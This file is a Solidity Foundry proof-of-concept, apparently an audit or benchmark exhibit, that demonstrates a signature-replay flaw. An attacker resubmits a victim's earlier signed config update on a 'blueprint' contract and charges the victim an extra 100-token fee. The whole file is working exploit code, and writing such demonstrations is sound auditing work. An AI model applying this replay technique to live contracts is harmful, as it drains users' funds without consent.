// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_456_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xBEEF);
    uint256 private constant FEE = 100e18;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupPayment();
        _fundAndApprove(victim);

        bytes32 requestID = _createAndPickup(victim);
        _legitimateUpdates(victim, requestID);
        _replay(victim, requestID);

        assertEq(mockToken.balanceOf(victim), 700e18, "replay did not charge victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _legitimateUpdates(address victim, bytes32 requestID) private {
        string memory cfgA = "configA";
        string memory cfgB = "configB";

        bytes memory sigA = _sign(cfgA);
        bytes memory sigB = _sign(cfgB);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, cfgA, sigA
        );

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, cfgB, sigB
        );
    }

    function _replay(address victim, bytes32 requestID) private {
        string memory cfgA = "configA";
        bytes memory sigA = _sign(cfgA);

        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, cfgA, sigA
        );
    }

    function _sign(string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, cfg, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
